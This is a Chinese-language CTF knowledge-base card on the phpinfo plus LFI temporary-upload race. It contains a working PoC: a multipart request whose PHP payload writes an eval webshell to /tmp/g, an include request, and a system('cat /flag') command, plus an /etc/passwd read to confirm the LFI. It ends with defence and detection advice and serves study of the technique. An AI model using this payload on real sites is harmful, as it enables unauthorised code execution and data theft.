---
id: ctf-web-phpinfo-lfi-tmp-upload-buffer-window-race
title: PHPInfo 页面 + LFI 临时文件包含 race：向 phpinfo 发超大填充 multipart 带马请求，趁 4096 缓冲输出未结束时用 LFI 包含 /tmp/phpXXXXXX 临时文件 getshell
type: scenario
domain: ctf
path: ctf/web
technique: phpinfo-lfi-upload-temp-file-window-race
tags:
- ctf
- web
- php
- lfi
- file-inclusion
- phpinfo
- temp-file
- race
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1301
  verified_at: '2026-12-15T11:00:31+08:00'
  notes: 已对照原文核对；图 12 lfi.php?file=/etc/passwd 验证 LFI、图 13-15 phpinfolfi 脚本与运行（159/1000）、图 16-18 /tmp/g&1=system 执行 ls/cat flag 均一致；原文自述作者本人 race 未成功、由同场他人先写入 /tmp/g 完成后续，本卡为 vulhub php/inclusion 的成熟公开手法故保留，但需知本篇本身未独立跑通；dedup 与 session.upload_progress 卡(0.9074)/access-log 卡(0.8916)差异成立；非组件类无版本字段。
url: /docs/ctf/web/ctf-web-phpinfo-lfi-tmp-upload-buffer-window-race/
draft: false
kb_aliases:
- phpinfo LFI 临时文件
- phpinfo 包含临时文件 getshell
- 文件包含 + phpinfo 竞争
- tmp_name 竞争包含
- inclusion phpinfo
- phpinfolfi
---

## 一句话结论

存在 LFI 且能找到 `phpinfo.php` 页面时：向 phpinfo 发一个带上传文件部件的 multipart POST，把 GET/头/Cookie 塞满垃圾数据让 phpinfo 输出巨大；PHP 会先把上传内容写成临时文件（/tmp/phpXXXXXX，请求结束才删）并把 `$_FILES[...][tmp_name]` 打印在 phpinfo 页面里。用原生 socket 边读响应（每次 4096 字节）边匹配 tmp_name，一拿到就立刻经 LFI 页包含该临时文件——此时第一个请求还没结束、临时文件还在——即可包含执行上传的 PHP 代码完成 getshell。

## 原理

- **上传临时文件的生命周期**：只要 POST 带文件部件，不管业务代码是否处理上传，PHP 都会把内容存为 /tmp/phpXXXXXX（默认 6 个随机字符），**请求结束后**才删除。
- **phpinfo 是信息出口**：phpinfo 会打印当前请求上下文全部变量，包括 `$_FILES[...][tmp_name]`（临时文件名）。LFI 与 phpinfo 通常是两个页面，先发 phpinfo 拿到 tmp_name 再发 LFI 时临时文件已被删——所以要做竞争。
- **缓冲窗口**：phpinfo 输出被垃圾数据撑得很大；PHP 默认输出缓冲 4096 字节/块，不是一次性发完。用原生 socket 逐块读，只要读到 tmp_name 就立即发第二个请求（LFI）——第一个请求的 socket 还没结束、PHP 仍在输出，临时文件尚未删除 → 包含成功。
- 上传的“恶意文件”内容：`<?php file_put_contents('/tmp/g', '<?=eval($_REQUEST[1])?>')?>` —— 被包含执行后往 /tmp/g 写入一个可复用的一句话 webshell（`?file=/tmp/g&1=system('id');` 再执行命令）。
- 判据：LFI 响应里能找到 `Security Test` 标记/临时文件内容，即包含成功；失败重试多线程。

## 触发条件

- 站点有任意文件包含（LFI）页面（如 `lfi.php?file=`），可包含 /tmp 下的 php 临时文件。
- 站内可访问 phpinfo 页面（常见于源码注释、调试页如 phpinfo.php）。
- PHP 默认 temp 目录与 LFI 可读 /tmp；上传请求即使业务不处理也会落临时文件。

## 利用步骤

1. 从源码注释等发现 `phpinfo.php`；用 `lfi.php?file=/etc/passwd` 确认 LFI。
2. 用 phpinfo+LFI 竞争脚本（vulhub 的 phpinfolfi.py 改 host/path）：
   - REQ1：POST phpinfo.php，multipart 带上述 file_put_contents 载荷，GET/Cookie/头各塞 5000 字节垃圾；
   - 原生 socket 逐 4096 读，正则取 `[tmp_name] =>` 后的临时路径；
   - 立刻用第二 socket 请求 `lfi.php?file=<tmp_name>` 触发包含。
3. 多线程重试，直到 `/tmp/g` 被写入。
4. 请求 `lfi.php?file=/tmp/g&1=system('ls');` / `system('cat /flag');` 执行命令拿 flag。

## PoC

```text
POST /phpinfo.php HTTP/1.1
Auth/GET/Cookie/头各塞 5000 字节 'A' 垃圾
Content-Type: multipart/form-data; boundary=---7dbff1ded0714

-----------------------------7dbff1ded0714
Content-Disposition: form-data; name="dummyname"; filename="test.txt"
Content-Type: text/plain

Security Test
<?php file_put_contents('/tmp/g', '<?=eval($_REQUEST[1])?>')?>
-----------------------------7dbff1ded0714--
```

```text
# 读到 tmp_name 后立即（同一时间窗内）
GET /lfi.php?file=/tmp/phpXXXXXX HTTP/1.1

# 成功后
GET /lfi.php?file=/tmp/g&1=system('cat%20/flag');
```

## 变体与关联

- 变体：临时文件名格式为 `/tmp/php` + 6 随机字符（长度按 PHP 版本略有差异，脚本里 `i+17:i+31` 取 14 字符段）。
- 变体：无法 race 时可用其他临时文件持久化法——`session.upload_progress` 写 session 文件、`phpinfo` 的 `tmp_name` 泄露 + `utf-8` 崩溃使 tmp 文件残留等。
- 关联：[[web-php-file-inclusion-base64-path-param-traversal-upload-temp-include-rce]]、[[web-php-file-inclusion-check-then-include-toctou-zlib-temp-race]]（TOCTOU 临时文件）、[[web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi]]。
- 边界：phpinfo 页面被删/不可达、phpinfo 输出被截断或 disable_functions 限制、无 LFI 时无效；并发/网络需够快。

## 检测与防御

- 防御：删除生产环境 phpinfo/调试页；临时目录不可被 LFI 包含（open_basedir 限制、LFI 修掉）；`session.upload_progress.enabled=Off`。
- 检测：请求 phpinfo.php 的 multipart 上传 + 紧随其后的 LFI 访问 /tmp/php*；超长 header/GET（大量填充）的请求特征。
